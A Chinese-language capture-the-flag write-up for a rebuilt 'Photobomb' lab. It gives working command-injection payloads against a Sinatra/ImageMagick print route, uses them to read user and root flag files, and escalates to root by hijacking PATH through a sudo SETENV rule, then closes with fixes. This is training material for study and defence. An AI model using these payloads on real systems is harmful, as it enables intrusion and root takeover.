# Photobomb — Writeup

## 1. 侦察与公开入口

本题从靶机初始状态开始。以下命令均在攻击沙箱中执行，将 TARGET_IP 替换为当前实例的靶机 IP：

~~~bash
$ TARGET_IP=10.10.10.10
$ TARGET="http://$TARGET_IP"
$ AUTH='pH0t0:b0Mb!'
$ PHOTO='voicu-apostol-MWER49YaD-M-unsplash.jpg'
$ nmap -sC -sV -p 22,80 "$TARGET_IP"
~~~

访问首页和打印入口：

~~~bash
$ curl -i "$TARGET/"
HTTP/1.1 200 OK
$ curl -i "$TARGET/printer"
HTTP/1.1 401 Unauthorized
WWW-Authenticate: Basic realm="Photobomb Printer"
~~~

打印页面受 HTTP Basic Authentication 保护。先检查首页加载的 JavaScript：

~~~bash
$ curl -sS "$TARGET/photobomb.js"
~~~

脚本包含技术支持账号线索。使用发现的凭据访问打印页面：

~~~bash
$ curl -i -u "$AUTH" "$TARGET/printer"
HTTP/1.1 200 OK
~~~

## 2. 确认正常图片处理

先提交一次正常图片转换请求，确认服务确实调用 ImageMagick：

~~~bash
$ curl -sS -u "$AUTH" \
    --data-urlencode "photo=$PHOTO" \
    --data-urlencode "filetype=jpg" \
    --data-urlencode "dimensions=300x200" \
    "$TARGET/printer" -o /tmp/photobomb-normal.jpg
$ file /tmp/photobomb-normal.jpg
~~~

正常请求应返回 JPEG 文件。当前 Sinatra 路由只检查 filetype 是否以 jpg 或 png 开头，随后把用户输入拼接到传递给 system() 的命令字符串中。前缀校验没有阻止后续 shell 元字符，因此合法格式前缀后仍可追加命令。

## 3. 命令注入与 User Flag

先用 id 确认命令执行身份，将结果写入应用已有的静态文件目录，再通过 HTTP 读取：

~~~bash
$ ID_PAYLOAD='jpg; /usr/bin/id > public/ui_images/identity-proof.txt;#'
$ curl -sS -o /dev/null -u "$AUTH" \
    --data-urlencode "photo=$PHOTO" \
    --data-urlencode "filetype=$ID_PAYLOAD" \
    --data-urlencode "dimensions=777x555" \
    "$TARGET/printer"
$ curl -fsS "$TARGET/ui_images/identity-proof.txt"
uid=1000(wizard) gid=1000(wizard) groups=1000(wizard)
~~~

命令以 wizard 用户身份执行。接下来读取该账户的 User Flag：

~~~bash
$ USER_PAYLOAD='jpg; /bin/cp /home/wizard/user.txt public/ui_images/user-proof.txt;#'
$ curl -sS -o /dev/null -u "$AUTH" \
    --data-urlencode "photo=$PHOTO" \
    --data-urlencode "filetype=$USER_PAYLOAD" \
    --data-urlencode "dimensions=600x400" \
    "$TARGET/printer"
$ curl -fsS "$TARGET/ui_images/user-proof.txt"
TTP{...}
~~~

TTP{...} 是当前实例的 User Flag 占位符，提交时使用靶机实际返回的值。

注入请求本身可能返回打印错误：应用在执行命令后还会检查预期的图片输出文件，而注入后的 filetype 不再对应正常文件名。判断命令是否执行，应读取 identity-proof.txt 或 user-proof.txt，不要只看打印请求的 HTTP 状态码。

## 4. 枚举 sudo 授权

通过相同的命令注入点执行 sudo -n -l：

~~~bash
$ SUDO_PAYLOAD='jpg; /usr/bin/sudo -n -l > public/ui_images/sudo-rules.txt 2>&1;#'
$ curl -sS -o /dev/null -u "$AUTH" \
    --data-urlencode "photo=$PHOTO" \
    --data-urlencode "filetype=$SUDO_PAYLOAD" \
    --data-urlencode "dimensions=1000x1500" \
    "$TARGET/printer"
$ curl -fsS "$TARGET/ui_images/sudo-rules.txt"
~~~

关键授权项为：

~~~text
(root) SETENV: NOPASSWD: /opt/cleanup.sh
~~~

这表示 wizard 可以免密以 root 身份运行 /opt/cleanup.sh，并且 sudoers 规则允许设置环境变量。继续读取维护脚本：

~~~bash
$ CLEANUP_PAYLOAD='jpg; /bin/cat /opt/cleanup.sh > public/ui_images/cleanup.sh;#'
$ curl -sS -o /dev/null -u "$AUTH" \
    --data-urlencode "photo=$PHOTO" \
    --data-urlencode "filetype=$CLEANUP_PAYLOAD" \
    --data-urlencode "dimensions=1000x1501" \
    "$TARGET/printer"
$ curl -fsS "$TARGET/ui_images/cleanup.sh"
~~~

脚本最后使用相对名称调用 find，而不是 /usr/bin/find：

~~~bash
find source_images -type f -name '*.jpg' -exec chown root:root {} \;
~~~

脚本先切换到 /home/wizard/photobomb，而该目录由 wizard 控制。再查看它加载的 Bash 配置：

~~~bash
$ BASHRC_PAYLOAD='jpg; /bin/cat /opt/.bashrc > public/ui_images/opt-bashrc.txt;#'
$ curl -sS -o /dev/null -u "$AUTH" \
    --data-urlencode "photo=$PHOTO" \
    --data-urlencode "filetype=$BASHRC_PAYLOAD" \
    --data-urlencode "dimensions=1000x1502" \
    "$TARGET/printer"
$ curl -fsS "$TARGET/ui_images/opt-bashrc.txt"
~~~

其中的 enable -n [ 会禁用 Bash 内建的 [，使该命令也需要通过 PATH 查找。

## 5. PATH Hijacking 与 Root Flag

当前权限边界已经明确：

- wizard 可以免密运行 /opt/cleanup.sh。
- sudoers 允许调用者设置 PATH。
- 维护脚本在 wizard 可写的工作目录中调用相对名称 find。

因此，在 /home/wizard/photobomb 中创建同名 find，并把该目录放到 PATH 首位。自定义脚本将在 root 上下文中记录身份并读取 Root Flag：

~~~bash
$ ROOT_PAYLOAD=$(cat <<'PAYLOAD'
jpg; printf '%s\n' '#!/bin/sh' '/usr/bin/id > /home/wizard/photobomb/public/ui_images/root-proof.txt' '/bin/cat /root/root.txt >> /home/wizard/photobomb/public/ui_images/root-proof.txt' > /home/wizard/photobomb/find; chmod 0755 /home/wizard/photobomb/find; /usr/bin/sudo -n PATH=/home/wizard/photobomb:/usr/bin:/bin /opt/cleanup.sh > /home/wizard/photobomb/public/ui_images/sudo-output.txt 2>&1;#
PAYLOAD
)
$ curl -sS -o /dev/null -u "$AUTH" \
    --data-urlencode "photo=$PHOTO" \
    --data-urlencode "filetype=$ROOT_PAYLOAD" \
    --data-urlencode "dimensions=150x100" \
    "$TARGET/printer"
~~~

读取执行证明：

~~~bash
$ curl -fsS "$TARGET/ui_images/root-proof.txt"
uid=0(root) gid=0(root) groups=0(root)
TTP{...}
~~~

UID 0 证明自定义 find 已在 root 上下文中执行；后续内容是从 /root/root.txt 读取的当前实例 Root Flag。TTP{...} 仅为占位符，提交时使用本次靶机实际返回的值。

如果没有生成 root-proof.txt，可以读取维护脚本的输出：

~~~bash
$ curl -fsS "$TARGET/ui_images/sudo-output.txt"
~~~

## 6. 漏洞根因与修复

Web 层的问题是将未经严格约束的 filetype 拼接到 shell 命令。应使用参数数组调用 ImageMagick，并对格式、尺寸和文件名实施完整白名单校验。

本地提权层的问题是 sudoers 允许设置 PATH，而 root 维护脚本又在普通用户可写的工作目录中通过相对名称调用 find。修复时应使用绝对路径、移除不必要的 SETENV，并确保 root 脚本及其工作目录不受低权限用户控制。

## 当前实现与原题的差异

原题的 Sinatra 应用没有公开的官方源码仓库。当前 TTP Lab 根据公开页面、JavaScript、请求行为和公开 Writeup 独立重建业务路由；当前镜像使用 Alpine、Ruby/Sinatra、Nginx、ImageMagick 和 OpenSSH，并非原题 Ubuntu 主机的逐字节副本。

当前利用通过 HTTP 将命令输出写入应用现有静态目录，不要求建立反向 Shell；命令仍由真实目标进程执行。详细的单一考点步骤分别见 [Image Conversion](../photobomb-image-conversion/writeup.md) 和 [Maintenance Path](../photobomb-path-hijack/writeup.md)。

## 参考资料

- 0xdf， [HTB: Photobomb](https://0xdf.gitlab.io/2023/02/11/htb-photobomb.html)：原题命令注入、sudo SETENV 与 PATH Hijacking 分析。
- [Ruby 2.7 — Kernel#system](https://docs.ruby-lang.org/en/2.7.0/Kernel.html#method-i-system)
- [sudoers(5)](https://man7.org/linux/man-pages/man5/sudoers.5.html)
- [Bash Reference Manual](https://www.gnu.org/software/bash/manual/bash.html)
